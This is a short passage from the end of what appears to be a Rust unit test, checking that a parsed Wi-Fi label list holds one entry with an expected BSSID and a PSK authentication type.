        assert_eq!(labels.len(), 1);
        assert_eq!(labels[0].0, BSSID);
        assert_eq!(labels[0].2, AKM_PSK);
    }
}
